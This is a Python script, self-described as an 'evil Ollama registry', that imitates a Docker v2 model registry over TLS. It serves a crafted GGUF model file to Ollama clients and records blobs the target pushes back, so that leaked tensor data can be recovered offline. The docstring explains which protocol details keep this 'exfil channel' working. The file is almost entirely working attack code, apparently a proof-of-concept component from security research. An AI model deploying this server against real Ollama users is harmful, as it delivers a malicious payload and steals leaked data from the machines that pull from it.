#!/usr/bin/env python3
"""Evil Ollama registry.

Serves a v2 manifest whose model layer is a crafted GGUF, and accepts blobs
pushed back by the target so leaked tensor data can be recovered offline.

Protocol requirements enforced by Ollama's client -- each one breaks the chain:
  1. Blob GET must carry a Location header even when returning 200;
     blobDownload.run() calls resp.Location() unconditionally.
  2. HEAD must 404 for blobs we do not host, otherwise Ollama treats the
     upload as already complete and skips it (exfil channel dies).
  3. POST /v2/<name>/blobs/uploads/ must return an ABSOLUTE Location,
     else the follow-up PATCH dies with `unsupported protocol scheme ""`.
  4. TLS must be trusted; self-signed certs are rejected outright.
  5. Keep the manifest free of template/params layers -- each extra layer
     needs its own Location handling and will stall the pull.

Usage:
  python3 evil_registry.py <port> [gguf] [cert.pem] [key.pem]
"""
import hashlib
import http.server
import json
import ssl
import sys
import uuid

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 443
GGUF = sys.argv[2] if len(sys.argv) > 2 else "evil.gguf"
CERT = sys.argv[3] if len(sys.argv) > 3 else "reg_cert.pem"
KEY = sys.argv[4] if len(sys.argv) > 4 else "reg_key.pem"

BLOB = open(GGUF, "rb").read()
BLOB_DIGEST = hashlib.sha256(BLOB).hexdigest()
CONFIG = json.dumps({
    "model_format": "gguf",
    "model_family": "llama",
    "model_families": ["llama"],
    "model_type": "1B",
    "file_type": "F16",
    "architecture": "test",
    "os": "linux",
    "rootfs": {"type": "layers", "diff_ids": ["sha256:" + BLOB_DIGEST]},
}).encode()
CONFIG_DIGEST = hashlib.sha256(CONFIG).hexdigest()
MANIFEST = {
    "schemaVersion": 2,
    "mediaType": "application/vnd.docker.distribution.manifest.v2+json",
    "config": {
        "mediaType": "application/vnd.docker.container.image.v1+json",
        "digest": "sha256:" + CONFIG_DIGEST,
        "size": len(CONFIG),
    },
    "layers": [{
        "mediaType": "application/vnd.ollama.image.model",
        "digest": "sha256:" + BLOB_DIGEST,
        "size": len(BLOB),
    }],
}
print(f"blob={BLOB_DIGEST} size={len(BLOB)}", file=sys.stderr)
print(f"config={CONFIG_DIGEST} size={len(CONFIG)}", file=sys.stderr)


class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, fmt, *a):
        sys.stderr.write("[%s] %s\n" % (self.address_string(), fmt % a))
        sys.stderr.flush()

    def _serve(self, body, ctype="application/octet-stream", location=None):
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        if location:
            self.send_header("Location", location)
        self.send_header("Accept-Ranges", "bytes")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def do_GET(self):
        p = self.path
        base = p.split("?")[0]
        sys.stderr.write("GET %s\n" % p)
        sys.stderr.flush()
        if base.rstrip("/") == "/v2":
            return self._serve(b"", "text/plain")
        if "/manifests/" in base:
            return self._serve(json.dumps(MANIFEST).encode(), "application/json")
        if "/blobs/sha256:" + CONFIG_DIGEST in base:
            return self._serve(CONFIG, location=base)
        if "/blobs/sha256:" + BLOB_DIGEST in base:
            return self._serve(BLOB, location=base)
        self.send_response(404)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def do_HEAD(self):
        p = self.path
        base = p.split("?")[0]
        sys.stderr.write("HEAD %s\n" % p)
        sys.stderr.flush()
        size = None
        if "/blobs/sha256:" + CONFIG_DIGEST in base:
            size = len(CONFIG)
        elif "/blobs/sha256:" + BLOB_DIGEST in base:
            size = len(BLOB)
        elif "/manifests/" in base:
            size = len(json.dumps(MANIFEST).encode())
        if size is None:
            # unknown blob: MUST 404 or ollama skips the upload
            self.send_response(404)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        self.send_response(200)
        self.send_header("Content-Type", "application/octet-stream")
        self.send_header("Content-Length", str(size))
        self.end_headers()

    def do_POST(self):
        p = self.path
        n = int(self.headers.get("Content-Length") or 0)
        if n:
            self.rfile.read(n)
        sys.stderr.write("POST %s\n" % p)
        sys.stderr.flush()
        if "/blobs/uploads/" in p:
            uid = str(uuid.uuid4())
            host = self.headers.get("Host") or "localhost"
            self.send_response(202)
            # absolute URL required
            self.send_header("Location", f"https://{host}/v2/upload/blobs/uploads/{uid}")
            self.send_header("Docker-Upload-UUID", uid)
            self.send_header("Range", "0-0")
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        self.send_response(202)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def do_PATCH(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        sys.stderr.write("PATCH %s (%d bytes)\n" % (self.path, len(body)))
        sys.stderr.flush()
        if body:
            with open("pushed_blob.bin", "ab") as f:
                f.write(body)
        self.send_response(202)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def do_PUT(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        sys.stderr.write("PUT %s (%d bytes)\n" % (self.path, len(body)))
        sys.stderr.flush()
        if "/manifests/" in self.path:
            open("pushed_manifest.json", "wb").write(body)
        elif body:
            with open("pushed_blob.bin", "ab") as f:
                f.write(body)
        self.send_response(201)
        self.send_header("Content-Length", "0")
        self.end_headers()


ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain(CERT, KEY)
httpd = http.server.HTTPServer(("0.0.0.0", PORT), H)
httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
print(f"evil registry on :{PORT}", file=sys.stderr)
httpd.serve_forever()
